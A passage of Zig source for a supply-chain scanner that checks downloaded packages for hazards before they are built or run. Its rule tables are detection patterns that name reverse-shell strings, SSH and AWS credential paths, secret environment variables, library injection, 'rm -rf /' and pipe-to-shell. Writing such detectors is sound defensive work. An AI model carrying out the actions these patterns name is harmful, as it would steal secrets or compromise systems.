//! Heuristic static supply-chain scanner for `quickpack` (`qpk scan`).
//!
//! Pattern and structural checks catch common obvious hazards before building, `dlopen`ing,
//! or running downloaded trees, but text-rule scanning is a heuristic only and cannot prove
//! safety against obfuscated or dynamic code (e.g. `importlib.import_module('sub'+'process')`).
//!
//! Recursively inspects `.quickpack/` (or any target directory/file) BEFORE building,
//! `dlopen`ing, or running any downloaded weights, kernels, backends, or scripts:
//! - Uses `lstat` / `fstatat(AT_SYMLINK_NOFOLLOW)` on top-level targets and every directory entry
//!   (never trusting `d_type` alone for `DT_UNKNOWN` / symlinks)
//! - Flags symlinks (`symlink-detected`) and special files (`unexpected-special-file`: FIFO,
//!   devices, sockets) without ever following or opening them
//! - Opens regular files with `O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC` and verifies `S_IFREG` via `fstat`
//! - Validates `.safetensors` and `.gguf` headers before skipping text scan (spoofed files emit
//!   HIGH `spoofed-weight-file` and are still fully text-scanned)
//! - Flags unsafe deserialization weight formats (`.pkl`, `.pickle`, `.pt`, `.pth`, `.ckpt`, `.joblib`)
//! - Flags unexpected Mach-O (32/64/Fat32/Fat64) / ELF / PE / ar / WebAssembly native binaries
//!   outside anchored store dirs. During post-build install scanning (`fetcher.scanPackage`), at
//!   most the single declared entrypoint shared library produced by an approved build (for any
//!   package kind: `backend`, `kernel`, `model`, `lib`) is exempted from `unexpected-native-binary`,
//!   and only after verifying it exists as a regular file whose header identifies a shared library
//!   for the install target OS (`MH_DYLIB` on macOS, `ET_DYN` with no `PT_INTERP` on Linux). Pre-build downloaded
//!   sources, `--no-build` installs, symlinks (`symlink-detected`), non-shared-library binaries
//!   (executables, `ar` archives, WebAssembly), missing declared outputs, and any additional native
//!   binary produced by the build's process group (which `tools.zig` tears down before `admitTree`
//!   and scanning) remain strictly blocked.
//! - Package mode (`ScanMode.package`) skips nothing. Project mode (`ScanMode.project`) skips only
//!   real root `.git` storage (`objects`, `logs`, `refs` under a `manifest.isGitMetadataSegment` dir)
//!   while text-scanning every hook and config (`hooks/*`, `config`, `config.worktree`,
//!   `modules/*/hooks/*`, `modules/*/config`, `worktrees/*/config`)
//! - Flags Unicode Trojan Source bidirectional control characters (U+061C, U+202A..U+202E, U+2066..U+2069)
//! - Chunk-scans text/source/build/script files (up to 64 MiB, flagging >2 MiB and embedded NULs)
//!   for network exfiltration, credential harvesting, persistence/privilege escalation, obfuscation,
//!   `DYLD_INSERT_LIBRARIES`, and unsafe subprocess/build execution.
//! - Root-only `security.waive:` entries (`path`, `sha256`, `reason`) in `quickpack.yaml` apply
//!   only during `qpk publish` to content-pinned text-heuristic findings and are ignored in
//!   dependencies. They never waive symlinks, special files, unexpected native binaries, hidden
//!   bidirectional Unicode marks, embedded NUL bytes, unsafe or spoofed weights, or unreadable/oversized files.

const std = @import("std");
const fsopen = @import("fsopen");
const qsyaml = @import("qsyaml");
const declaration = @import("declaration.zig");
const manifest = @import("manifest.zig");
const binary_inspect = @import("binary_inspect.zig");

const Allocator = std.mem.Allocator;

pub const ScanMode = enum {
    /// Installed package tree: skips nothing.
    package,
    /// Project root: skips only real `.git` storage (`objects`, `logs`, `refs`) matched via
    /// `manifest.isGitMetadataSegment`, while text-scanning every hook and config.
    project,
};

pub const NativeTrust = struct {
    /// Exact real paths of verified wired store binaries (flat copies + their package sources).
    trusted_files: ?*const std.StringHashMapUnmanaged(void) = null,
    /// Real path of the project root when scanning in `.project` mode (trusts
    /// `<project_root>/zig-out/bin/*` and `<project_root>/zig-out/lib/*`).
    project_root: ?[]const u8 = null,
};

/// Real path of the scan target, looked up once. The walk opens every entry below it by name and
/// never follows a link, so the real path of an entry is this path plus the names walked.
/// A lookup per file is slow: for a relative path, macOS lists the parents of the current folder
/// each time (up to 38 ms per file).
const RealRoot = struct {
    /// Null when the target cannot be resolved: then no native binary is trusted.
    real: ?[]const u8,
    /// Length of the target in the paths that the walk reports.
    display_len: usize,

    fn pathAlloc(self: RealRoot, a: Allocator, display_path: []const u8) Allocator.Error!?[]u8 {
        const real = self.real orelse return null;
        const below = display_path[self.display_len..];
        const base = if (below.len > 0 and below[0] == '/') std.mem.trimEnd(u8, real, "/") else real;
        return try std.mem.concat(a, u8, &.{ base, below });
    }
};

pub const ScanError = error{
    TargetNotFound,
    UnreadableTarget,
    OutOfMemory,
};

pub const Severity = enum {
    high,
    medium,

    pub fn label(self: Severity) []const u8 {
        return switch (self) {
            .high => "HIGH",
            .medium => "MED",
        };
    }
};

pub const Finding = struct {
    severity: Severity,
    path: []u8,
    line: usize, // 0 for file-level findings
    rule: []const u8,
    detail: []u8,
    /// True ONLY for line-level text-heuristic rules (`scanLine` / `scanBuildScriptLine`).
    /// Structural, binary, symlink, special-file, bidi, NUL, unsafe/spoofed-weight,
    /// unreadable, oversized, and depth findings always stay `false` and cannot be waived.
    waivable: bool = false,

    pub fn deinit(self: *Finding, a: Allocator) void {
        a.free(self.path);
        a.free(self.detail);
    }
};

pub const SecurityWaiver = @import("security_policy.zig").SecurityWaiver;
pub const SecurityPolicy = @import("security_policy.zig").SecurityPolicy;

pub const ScanReport = struct {
    allocator: Allocator,
    files_scanned: usize = 0,
    bytes_scanned: u64 = 0,
    high_count: usize = 0,
    medium_count: usize = 0,
    findings: std.ArrayListUnmanaged(Finding) = .empty,

    pub fn init(allocator: Allocator) ScanReport {
        return .{ .allocator = allocator };
    }

    pub fn deinit(self: *ScanReport) void {
        for (self.findings.items) |*f| f.deinit(self.allocator);
        self.findings.deinit(self.allocator);
    }

    fn addFindingWithKind(
        self: *ScanReport,
        severity: Severity,
        path: []const u8,
        line: usize,
        rule: []const u8,
        detail: []const u8,
        waivable: bool,
    ) !void {
        const p_dup = try self.allocator.dupe(u8, path);
        errdefer self.allocator.free(p_dup);
        const d_dup = try self.allocator.dupe(u8, detail);
        errdefer self.allocator.free(d_dup);
        try self.findings.append(self.allocator, .{
            .severity = severity,
            .path = p_dup,
            .line = line,
            .rule = rule,
            .detail = d_dup,
            .waivable = waivable,
        });
        switch (severity) {
            .high => self.high_count += 1,
            .medium => self.medium_count += 1,
        }
    }

    pub fn addFinding(
        self: *ScanReport,
        severity: Severity,
        path: []const u8,
        line: usize,
        rule: []const u8,
        detail: []const u8,
    ) !void {
        try self.addFindingWithKind(severity, path, line, rule, detail, false);
    }

    fn addTextFinding(
        self: *ScanReport,
        severity: Severity,
        path: []const u8,
        line: usize,
        rule: []const u8,
        detail: []const u8,
    ) !void {
        std.debug.assert(line > 0);
        try self.addFindingWithKind(severity, path, line, rule, detail, true);
    }
};

const PatternRule = struct {
    needle: []const u8,
    severity: Severity,
    rule: []const u8,
    require_word_start: bool = false,
    require_word_end: bool = false,
    ignore_case: bool = true,
};

const TEXT_RULES = [_]PatternRule{
    // Network exfiltration / reverse shells (pipe-to-shell handled by `matchesPipeToShell`)
    .{ .needle = "/dev/tcp/", .severity = .high, .rule = "reverse-shell" },
    .{ .needle = "nc -e", .severity = .high, .rule = "reverse-shell", .require_word_start = true },
    .{ .needle = "curl ", .severity = .medium, .rule = "network-tool", .require_word_start = true },
    .{ .needle = "wget ", .severity = .medium, .rule = "network-tool", .require_word_start = true },
    // Credential & secret harvesting
    .{ .needle = ".ssh/id_", .severity = .high, .rule = "credential-access" },
    .{ .needle = ".aws/credentials", .severity = .high, .rule = "credential-access" },
    .{ .needle = "AWS_SECRET_ACCESS_KEY", .severity = .high, .rule = "secret-env" },
    .{ .needle = "OPENAI_API_KEY", .severity = .high, .rule = "secret-env" },
    .{ .needle = "ANTHROPIC_API_KEY", .severity = .high, .rule = "secret-env" },
    .{ .needle = declaration.GITHUB_TOKEN_VAR, .severity = .medium, .rule = "secret-env" },
    .{ .needle = declaration.HF_TOKEN_VAR, .severity = .medium, .rule = "secret-env" },
    .{ .needle = "find-generic-password", .severity = .high, .rule = "keychain-access" },
    // Persistence & library injection
    .{ .needle = "DYLD_INSERT_LIBRARIES", .severity = .high, .rule = "dylib-injection" },
    .{ .needle = "LD_PRELOAD", .severity = .high, .rule = "so-injection" },
    .{ .needle = "launchctl load", .severity = .high, .rule = "persistence" },
    .{ .needle = "crontab ", .severity = .high, .rule = "persistence", .require_word_start = true },
    .{ .needle = "sudo ", .severity = .high, .rule = "priv-escalation", .require_word_start = true },
    .{ .needle = "rm -rf /", .severity = .high, .rule = "destructive-rm" },
    // Obfuscation / unsafe dynamic execution (`trust_remote_code = true` handled by `matchesTrustRemoteCode`)
    .{ .needle = "base64 -d", .severity = .high, .rule = "obfuscated-payload" },
    .{ .needle = "base64 --decode", .severity = .high, .rule = "obfuscated-payload" },
    .{ .needle = "pickle.loads", .severity = .high, .rule = "unsafe-pickle" },
    .{ .needle = "torch.load(", .severity = .high, .rule = "unsafe-torch-load" },
    .{ .needle = "os.system(", .severity = .medium, .rule = "shell-exec" },
    .{ .needle = "subprocess.Popen", .severity = .medium, .rule = "shell-exec", .require_word_end = true },
    .{ .needle = "subprocess.run", .severity = .medium, .rule = "shell-exec", .require_word_end = true },
    .{ .needle = "subprocess.call", .severity = .medium, .rule = "shell-exec", .require_word_end = true },
    .{ .needle = "addSystemCommand", .severity = .medium, .rule = "build-exec", .require_word_start = true, .require_word_end = true },
    .{ .needle = "std.process.Child", .severity = .medium, .rule = "process-spawn", .require_word_start = true, .require_word_end = true },
};

// Dynamic source evaluation builtins. Zig has no runtime `eval`/`exec`, so only these rules are
// skipped for `.zig` sources (where `fn eval(` and `p.eval()` are ordinary identifiers).
const DYNAMIC_CODE_RULES = [_]PatternRule{
    .{ .needle = "eval(", .severity = .medium, .rule = "dynamic-eval", .require_word_start = true },
    .{ .needle = "exec(", .severity = .medium, .rule = "dynamic-exec", .require_word_start = true },
};

const UNSAFE_WEIGHT_EXTS = [_][]const u8{
    ".pkl",
    ".pickle",
    ".pt",
    ".pth",
    ".ckpt",
    ".joblib",
};

const KNOWN_TEXT_EXTS = [_][]const u8{
    ".sh",
    ".bash",
    ".zsh",
    ".py",
    ".js",
    ".ts",
    ".mjs",
    ".cjs",
    ".rb",
    ".pl",
    ".zig",
    ".zon",
    ".rs",
    ".c",
    ".h",
    ".cpp",
    ".cc",
    ".cxx",
    ".hpp",
    ".hh",
    ".hxx",
    ".m",
    ".mm",
    ".swift",
    ".metal",
    ".cmake",
    ".mk",
    ".toml",
    ".json",
    ".yaml",
    ".yml",
    ".patch",
    ".diff",
    ".md",
    ".txt",
};

const MAX_TEXT_SCAN_BYTES: u64 = 2 * 1024 * 1024; // 2 MiB threshold before emitting oversized-text-file
const MAX_CHUNK_SCAN_BYTES: u64 = 64 * 1024 * 1024; // 64 MiB chunked scan cap
const MAX_SAFETENSORS_HDR_BYTES: u64 = 128 * 1024 * 1024; // 128 MiB max valid safetensors JSON header
const CHUNK_SIZE: usize = 256 * 1024; // 256 KiB fixed chunk buffer (no fstat-size allocation OOB)
const CHUNK_OVERLAP_BYTES: usize = 256;
const MAX_SCAN_DEPTH: usize = 64;

fn isUnsafeWeightExt(path: []const u8) bool {
    for (UNSAFE_WEIGHT_EXTS) |ext| {
        if (std.ascii.endsWithIgnoreCase(path, ext)) return true;
    }
    return false;
}

fn pathBasename(path: []const u8) []const u8 {
    return if (std.mem.lastIndexOfScalar(u8, path, '/')) |i| path[i + 1 ..] else path;
}

fn isCargoBuildScript(path: []const u8) bool {
    return std.ascii.eqlIgnoreCase(pathBasename(path), "build.rs");
}

fn isZigSource(path: []const u8) bool {
    return std.ascii.endsWithIgnoreCase(path, ".zig");
}

fn isCMakeFile(path: []const u8) bool {
    const base = pathBasename(path);
    return std.ascii.eqlIgnoreCase(base, "CMakeLists.txt") or std.ascii.endsWithIgnoreCase(base, ".cmake");
}

fn isMakefile(path: []const u8) bool {
    const base = pathBasename(path);
    return std.ascii.eqlIgnoreCase(base, "Makefile") or
        std.ascii.eqlIgnoreCase(base, "GNUmakefile") or
        std.ascii.endsWithIgnoreCase(base, ".mk");
}

fn isKnownTextExt(path: []const u8) bool {
    if (isMakefile(path) or isCMakeFile(path)) return true;
    for (KNOWN_TEXT_EXTS) |ext| {
        if (std.ascii.endsWithIgnoreCase(path, ext)) return true;
    }
    return false;
}

fn isGitHookOrConfigSubpath(segs: []const []const u8) bool {
    if (segs.len == 0) return false;
    if (segs.len == 1) {
        return std.ascii.eqlIgnoreCase(segs[0], "config") or
            std.ascii.eqlIgnoreCase(segs[0], "config.worktree");
    }
    if (std.ascii.eqlIgnoreCase(segs[0], "hooks")) return true;
    if (std.ascii.eqlIgnoreCase(segs[0], "modules") or
        std.ascii.eqlIgnoreCase(segs[0], "worktrees"))
    {
        var i: usize = 1;
        while (i + 1 < segs.len) : (i += 1) {
            if (isGitHookOrConfigSubpath(segs[i + 1 ..])) return true;
        }
        return false;
    }
    return false;
}

fn isGitHookOrConfig(path: []const u8) bool {
    var seg_buf: [MAX_SCAN_DEPTH + 16][]const u8 = undefined;
    var count: usize = 0;
    var it = std.mem.tokenizeScalar(u8, path, '/');
    while (it.next()) |seg| {
        if (count >= seg_buf.len) break;
        seg_buf[count] = seg;
        count += 1;
    }
    const segs = seg_buf[0..count];
    for (segs, 0..) |seg, idx| {
        if (manifest.isGitMetadataSegment(seg)) {
            if (isGitHookOrConfigSubpath(segs[idx + 1 ..])) return true;
        }
    }
    return false;
}

fn hasDotDotSegment(path: []const u8) bool {
    var it = std.mem.splitScalar(u8, path, '/');
    while (it.next()) |seg| {
        if (std.mem.eql(u8, seg, "..")) return true;
    }
    return false;
}

/// True only when `file_real` is inside `<project_root>/zig-out/bin/` or `<project_root>/zig-out/lib/`.
fn isProjectBuildOutput(project_root: []const u8, file_real: []const u8) bool {
    if (project_root.len == 0 or file_real.len == 0) return false;
    if (hasDotDotSegment(file_real)) return false;
    const base = trimTrailingSlashes(project_root);
    const sub_rel = if (std.mem.eql(u8, base, "/")) blk: {
        if (file_real[0] != '/') return false;
        break :blk file_real[1..];
    } else blk: {
        if (file_real.len <= base.len + 1) return false;
        if (!std.mem.startsWith(u8, file_real, base) or file_real[base.len] != '/') return false;
        break :blk file_real[base.len + 1 ..];
    };
    return (std.mem.startsWith(u8, sub_rel, "zig-out/bin/") and sub_rel.len > "zig-out/bin/".len) or
        (std.mem.startsWith(u8, sub_rel, "zig-out/lib/") and sub_rel.len > "zig-out/lib/".len);
}

/// Native-binary trust comes only from a verified store wiring map or (in `.project` mode)
/// the project's own `<project_root>/zig-out/{bin,lib}/` build outputs.
pub fn isTrustedNativeBinary(mode: ScanMode, trust: NativeTrust, file_real: []const u8) bool {
    if (trust.trusted_files) |tf| {
        if (tf.contains(file_real)) return true;
    }
    if (mode == .project) {
        if (trust.project_root) |pr| {
            if (isProjectBuildOutput(pr, file_real)) return true;
        }
    }
    return false;
}

pub fn detectNativeBinaryMagic(header: []const u8) ?[]const u8 {
    // Unix ar static archive: `!<arch>\n` (8 bytes)
    if (header.len >= 8 and std.mem.eql(u8, header[0..8], "!<arch>\n")) return "ar static archive";
    if (header.len >= 4) {
        // ELF: 0x7F 'E' 'L' 'F'
        if (header[0] == 0x7f and header[1] == 'E' and header[2] == 'L' and header[3] == 'F') return "ELF binary";
        // WebAssembly binary module: 0x00 'a' 's' 'm'
        if (header[0] == 0x00 and header[1] == 'a' and header[2] == 's' and header[3] == 'm') return "WebAssembly binary";
        // Mach-O 32-bit, 64-bit, Fat 32-bit, and Fat 64-bit (big & little endian)
        const m = std.mem.readInt(u32, header[0..4], .big);
        if (m == 0xFEEDFACE or m == 0xCEFAEDFE or
            m == 0xFEEDFACF or m == 0xCFFAEDFE or
            m == 0xCAFEBABE or m == 0xBEBAFECA or
            m == 0xCAFEBABF or m == 0xBFBAFECA)
        {
            return "Mach-O binary";
        }
    }
    if (header.len >= 2 and header[0] == 'M' and header[1] == 'Z') return "PE/MZ binary";
    return null;
}

const MACHO_MAX_FAT_ARCHS = binary_inspect.MAX_FAT_ARCHES;
const ELF_MAX_PHNUM: u16 = 128;

pub const SharedLibFormat = manifest.SharedLibFormat;

/// Validates that `bytes` holds a genuine shared library for `format` (#1315) using the
/// single-owner Mach-O/Fat/ELF header walkers in `binary_inspect.zig`:
/// - `.macho`: thin Mach-O `MH_DYLIB` (32/64-bit) or universal Fat32/Fat64 where every arch slice
///   is an in-bounds `MH_DYLIB`.
/// - `.elf`: ELF32/ELF64 `ET_DYN` with no `PT_INTERP` program header (rejecting both `ET_EXEC`
///   and PIE `ET_DYN` executables).
pub fn isValidSharedLibraryBytes(bytes: []const u8, format: SharedLibFormat) bool {
    return switch (format) {
        .macho => binary_inspect.isValidMachoSharedLib(bytes, MACHO_MAX_FAT_ARCHS),
        .elf => binary_inspect.isValidElfSharedLib(bytes, ELF_MAX_PHNUM),
    };
}

/// Validate a GGUF file header: 4-byte magic `"GGUF"` and little-endian `u32` version `2` or `3`.
pub fn isValidGgufHeader(header: []const u8) bool {
    if (header.len < 8) return false;
    if (!std.mem.eql(u8, header[0..4], "GGUF")) return false;
    const version = std.mem.readInt(u32, header[4..8], .little);
    return version == 2 or version == 3;
}

/// Validate a safetensors file header: 8-byte little-endian `u64` header length `hdr_len`
/// with `2 <= hdr_len <= 128 MiB`, `8 + hdr_len <= file_size`, and leading JSON `'{'`.
pub fn isValidSafetensorsHeader(header: []const u8, file_size: u64) bool {
    if (header.len < 9 or file_size < 10) return false;
    const hdr_len = std.mem.readInt(u64, header[0..8], .little);
    if (hdr_len < 2 or hdr_len > MAX_SAFETENSORS_HDR_BYTES) return false;
    if (hdr_len > file_size - 8) return false;
    return header[8] == '{';
}

/// Detect UTF-8 encoded Unicode Trojan Source bidirectional control characters:
/// - U+061C (Arabic Letter Mark) = D8 9C
/// - U+202A..U+202E (LRE/RLE/PDF/LRO/RLO) = E2 80 AA..AE
/// - U+2066..U+2069 (LRI/RLI/FSI/PDI) = E2 81 A6..A9
pub fn hasBidiTrojanControl(bytes: []const u8) bool {
    var i: usize = 0;
    while (i < bytes.len) : (i += 1) {
        if (bytes[i] == 0xD8 and i + 1 < bytes.len and bytes[i + 1] == 0x9C) return true;
        if (bytes[i] == 0xE2 and i + 2 < bytes.len) {
            if (bytes[i + 1] == 0x80 and bytes[i + 2] >= 0xAA and bytes[i + 2] <= 0xAE) return true;
            if (bytes[i + 1] == 0x81 and bytes[i + 2] >= 0xA6 and bytes[i + 2] <= 0xA9) return true;
        }
    }
    return false;
}

fn isIdentChar(c: u8) bool {
    return std.ascii.isAlphanumeric(c) or c == '_';
}

fn startsWithIgnoreCase(haystack: []const u8, needle: []const u8) bool {
    if (haystack.len < needle.len) return false;
    return std.ascii.eqlIgnoreCase(haystack[0..needle.len], needle);
}

fn indexOfPosIgnoreCase(haystack: []const u8, start_index: usize, needle: []const u8) ?usize {
    if (needle.len == 0) return start_index;
    if (start_index + needle.len > haystack.len) return null;
    const first_lo = std.ascii.toLower(needle[0]);
    var i = start_index;
    const limit = haystack.len - needle.len;
    while (i <= limit) : (i += 1) {
        if (std.ascii.toLower(haystack[i]) == first_lo and
            std.ascii.eqlIgnoreCase(haystack[i .. i + needle.len], needle))
        {
            return i;
        }
    }
    return null;
}

/// Detect shell-pipe execution such as `| sh`, `|sh`, `| /bin/sh`, `| bash`, `| zsh`,
/// `| /usr/bin/env bash` while ignoring logical OR `||` and identifier prefixes like `| shift`.
fn matchesPipeToShell(line: []const u8) bool {
    var i: usize = 0;
    while (i < line.len) : (i += 1) {
        if (line[i] != '|') continue;
        if (i > 0 and line[i - 1] == '|') continue;
        if (i + 1 < line.len and line[i + 1] == '|') continue;

        var j = i + 1;
        while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
        if (j >= line.len) continue;

        var rem = line[j..];
        if (startsWithIgnoreCase(rem, "/usr/local/bin/")) {
            rem = rem["/usr/local/bin/".len..];
        } else if (startsWithIgnoreCase(rem, "/usr/bin/")) {
            rem = rem["/usr/bin/".len..];
        } else if (startsWithIgnoreCase(rem, "/bin/")) {
            rem = rem["/bin/".len..];
        }

        if (startsWithIgnoreCase(rem, "env") and rem.len > 3 and (rem[3] == ' ' or rem[3] == '\t')) {
            var k: usize = 3;
            while (k < rem.len and (rem[k] == ' ' or rem[k] == '\t')) : (k += 1) {}
            rem = rem[k..];
        }

        const shells = [_][]const u8{ "bash", "zsh", "sh" };
        for (shells) |sh| {
            if (startsWithIgnoreCase(rem, sh)) {
                if (rem.len == sh.len) return true;
                const next = rem[sh.len];
                if (isIdentChar(next) or next == ',' or next == '.' or next == ':' or next == '[' or next == '(' or next == '=') continue;
                // Ignore Zig payload captures like `for (shapes) |sh| {` where `|sh|` has no piped command.
                if (next == '|') {
                    const after_bar = rem[sh.len + 1 ..];
                    if (after_bar.len == 0 or after_bar[0] == ' ' or after_bar[0] == '\t' or after_bar[0] == '{' or after_bar[0] == '\r') {
                        continue;
                    }
                }
                return true;
            }
        }
    }
    return false;
}

/// Detect `trust_remote_code=True` (with optional spaces around `=`, case-insensitive).
fn matchesTrustRemoteCode(line: []const u8) bool {
    const key = "trust_remote_code";
    var pos: usize = 0;
    while (indexOfPosIgnoreCase(line, pos, key)) |idx| {
        var j = idx + key.len;
        while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
        if (j < line.len and line[j] == '=') {
            j += 1;
            while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
            if (startsWithIgnoreCase(line[j..], "true")) {
                const after = j + 4;
                if (after >= line.len or !isIdentChar(line[after])) return true;
            }
        }
        pos = idx + 1;
    }
    return false;
}

fn ruleMatchesLine(line: []const u8, rule: PatternRule) bool {
    var pos: usize = 0;
    while (if (rule.ignore_case)
        indexOfPosIgnoreCase(line, pos, rule.needle)
    else
        std.mem.indexOfPos(u8, line, pos, rule.needle)) |idx|
    {
        const end = idx + rule.needle.len;
        const ok_start = !rule.require_word_start or (idx == 0 or !isIdentChar(line[idx - 1]));
        const ok_end = !rule.require_word_end or (end >= line.len or !isIdentChar(line[end]));
        if (ok_start and ok_end) return true;
        pos = idx + 1;
    }
    return false;
}

/// Detect suspicious `Command::new(...)` shell/network invocations inside Cargo `build.rs`.
fn matchesCargoHostileCommand(line: []const u8) bool {
    const key = "Command::new";
    var pos: usize = 0;
    while (indexOfPosIgnoreCase(line, pos, key)) |idx| {
        var j = idx + key.len;
        while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
        if (j < line.len and line[j] == '(') {
            j += 1;
            while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
            if (j < line.len and line[j] == '"') {
                const start = j + 1;
                if (std.mem.indexOfScalarPos(u8, line, start, '"')) |end| {
                    const prog = pathBasename(line[start..end]);
                    const hostile_progs = [_][]const u8{
                        "sh", "bash", "zsh", "curl", "wget", "nc", "ncat", "python", "python3", "perl", "powershell", "cmd",
                    };
                    for (hostile_progs) |hp| {
                        if (std.ascii.eqlIgnoreCase(prog, hp)) return true;
                    }
                }
            }
        }
        pos = idx + 1;
    }
    return false;
}

/// Detect `file(DOWNLOAD ...)` inside CMakeLists.txt / *.cmake.
fn matchesCmakeFileDownload(line: []const u8) bool {
    var pos: usize = 0;
    while (indexOfPosIgnoreCase(line, pos, "file")) |idx| {
        const ok_start = idx == 0 or !isIdentChar(line[idx - 1]);
        if (ok_start) {
            var j = idx + 4;
            while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
            if (j < line.len and line[j] == '(') {
                j += 1;
                while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
                if (startsWithIgnoreCase(line[j..], "DOWNLOAD")) {
                    const after = j + "DOWNLOAD".len;
                    if (after >= line.len or !isIdentChar(line[after])) return true;
                }
            }
        }
        pos = idx + 1;
    }
    return false;
}

/// Detect `execute_process(... curl/wget/sh ...)` or `COMMAND <curl|wget|sh|bash|...>` in CMake files.
fn matchesCmakeHostileCommand(line: []const u8) bool {
    const has_exec = indexOfPosIgnoreCase(line, 0, "execute_process") != null;
    const has_cmd = ruleMatchesLine(line, .{ .needle = "COMMAND", .severity = .high, .rule = "cmake-hostile-command", .require_word_start = true, .require_word_end = true, .ignore_case = true });
    if (!has_exec and !has_cmd) return false;

    const hostile_tokens = [_][]const u8{
        "curl", "wget", "/bin/sh", "/bin/bash", "bash", "zsh", "ncat", "python", "python3", "perl", "base64",
    };
    for (hostile_tokens) |tok| {
        if (ruleMatchesLine(line, .{ .needle = tok, .severity = .high, .rule = "cmake-hostile-command", .require_word_start = true, .require_word_end = true, .ignore_case = true })) {
            return true;
        }
    }
    // Match standalone `sh` token after `COMMAND` or inside `execute_process(...)`.
    if (ruleMatchesLine(line, .{ .needle = "sh", .severity = .high, .rule = "cmake-hostile-command", .require_word_start = true, .require_word_end = true, .ignore_case = false })) {
        return true;
    }
    return false;
}

fn scanBuildScriptLine(report: *ScanReport, path: []const u8, line_no: usize, line: []const u8, capped: []const u8) !void {
    if (isCargoBuildScript(path)) {
        if (matchesCargoHostileCommand(line)) {
            try report.addTextFinding(.high, path, line_no, "cargo-build-shell", capped);
        }
        const cargo_high_rules = [_]PatternRule{
            .{ .needle = "std::net::", .severity = .high, .rule = "cargo-build-network" },
            .{ .needle = "TcpStream", .severity = .high, .rule = "cargo-build-network", .require_word_start = true, .require_word_end = true },
            .{ .needle = "UdpSocket", .severity = .high, .rule = "cargo-build-network", .require_word_start = true, .require_word_end = true },
            .{ .needle = "reqwest::", .severity = .high, .rule = "cargo-build-network" },
            .{ .needle = "ureq::", .severity = .high, .rule = "cargo-build-network" },
            .{ .needle = "env::vars(", .severity = .high, .rule = "cargo-build-env-exfil" },
            .{ .needle = "env::vars_os(", .severity = .high, .rule = "cargo-build-env-exfil" },
        };
        for (cargo_high_rules) |rule| {
            if (ruleMatchesLine(line, rule)) {
                try report.addTextFinding(rule.severity, path, line_no, rule.rule, capped);
            }
        }
        if (ruleMatchesLine(line, .{ .needle = "Command::new(", .severity = .medium, .rule = "cargo-build-exec" }) or
            ruleMatchesLine(line, .{ .needle = "std::process::Command", .severity = .medium, .rule = "cargo-build-exec" }))
        {
            try report.addTextFinding(.medium, path, line_no, "cargo-build-exec", capped);
        }
    } else if (isCMakeFile(path)) {
        if (matchesCmakeFileDownload(line)) {
            try report.addTextFinding(.high, path, line_no, "cmake-download", capped);
        }
        if (matchesCmakeHostileCommand(line)) {
            try report.addTextFinding(.high, path, line_no, "cmake-hostile-command", capped);
        } else if (indexOfPosIgnoreCase(line, 0, "execute_process") != null) {
            try report.addTextFinding(.medium, path, line_no, "cmake-execute-process", capped);
        }
    } else if (isMakefile(path)) {
        const mk_rules = [_]PatternRule{
            .{ .needle = "curl ", .severity = .high, .rule = "makefile-network-fetch", .require_word_start = true },
            .{ .needle = "wget ", .severity = .high, .rule = "makefile-network-fetch", .require_word_start = true },
            .{ .needle = "bash -c", .severity = .high, .rule = "makefile-shell-exec", .require_word_start = true },
            .{ .needle = "/bin/bash -c", .severity = .high, .rule = "makefile-shell-exec" },
            .{ .needle = "sh -c", .severity = .high, .rule = "makefile-shell-exec", .require_word_start = true },
            .{ .needle = "/bin/sh -c", .severity = .high, .rule = "makefile-shell-exec" },
            .{ .needle = "zsh -c", .severity = .high, .rule = "makefile-shell-exec", .require_word_start = true },
        };
        for (mk_rules) |rule| {
            if (ruleMatchesLine(line, rule)) {
                try report.addTextFinding(rule.severity, path, line_no, rule.rule, capped);
            }
        }
    }
}

fn scanLine(report: *ScanReport, path: []const u8, line_no: usize, line: []const u8) !void {
    const snippet = std.mem.trim(u8, line, " \t\r");
    const capped = snippet[0..@min(snippet.len, 120)];

    if (matchesPipeToShell(line)) {
        try report.addTextFinding(.high, path, line_no, "pipe-to-shell", capped);
    }
    if (matchesTrustRemoteCode(line)) {
        try report.addTextFinding(.high, path, line_no, "remote-code-exec", capped);
    }
    for (TEXT_RULES) |rule| {
        if (ruleMatchesLine(line, rule)) {
            try report.addTextFinding(rule.severity, path, line_no, rule.rule, capped);
        }
    }
    if (!isZigSource(path)) {
        for (DYNAMIC_CODE_RULES) |rule| {
            if (ruleMatchesLine(line, rule)) {
                try report.addTextFinding(rule.severity, path, line_no, rule.rule, capped);
            }
        }
    }
    try scanBuildScriptLine(report, path, line_no, line, capped);
}

/// Narrow basename allowlist for Hugging Face tokenizer vocabulary data files that legitimately
/// contain RTL/bidirectional Unicode codepoints as vocabulary tokens (e.g. Arabic/Hebrew tokens
/// in SentencePiece/Llama `tokenizer.json`). Exempts ONLY `trojan-bidi-unicode`; all other
/// supply-chain scan rules remain active on these files.
fn isTokenizerVocabData(path: []const u8) bool {
    const base = std.fs.path.basename(path);
    const names = [_][]const u8{
        "tokenizer.json",
        "vocab.json",
        "merges.txt",
        "added_tokens.json",
        "special_tokens_map.json",
        "tokenizer_config.json",
    };
    for (names) |n| {
        if (std.ascii.eqlIgnoreCase(base, n)) return true;
    }
    return false;
}

/// Scan an in-memory buffer for paranoid supply-chain rules (also used by unit tests).
pub fn scanTextBuffer(report: *ScanReport, path: []const u8, content: []const u8) !void {
    if (!isTokenizerVocabData(path) and hasBidiTrojanControl(content)) {
        try report.addFinding(.high, path, 0, "trojan-bidi-unicode", "contains hidden bidirectional Unicode control characters");
    }
    var line_no: usize = 0;
    var it = std.mem.splitScalar(u8, content, '\n');
    while (it.next()) |line| {
        line_no += 1;
        try scanLine(report, path, line_no, line);
    }
}

fn isProbablyBinary(buf: []const u8) bool {
    const check_len = @min(buf.len, 512);
    for (buf[0..check_len]) |b| {
        if (b == 0) return true;
    }
    return false;
}

const ReadResult = struct {
    n: usize,
    eof: bool,
    failed: bool,
};

fn readChunk(fd: std.posix.fd_t, dst: []u8) ReadResult {
    var total: usize = 0;
    while (total < dst.len) {
        const nr = std.posix.read(fd, dst[total..]) catch {
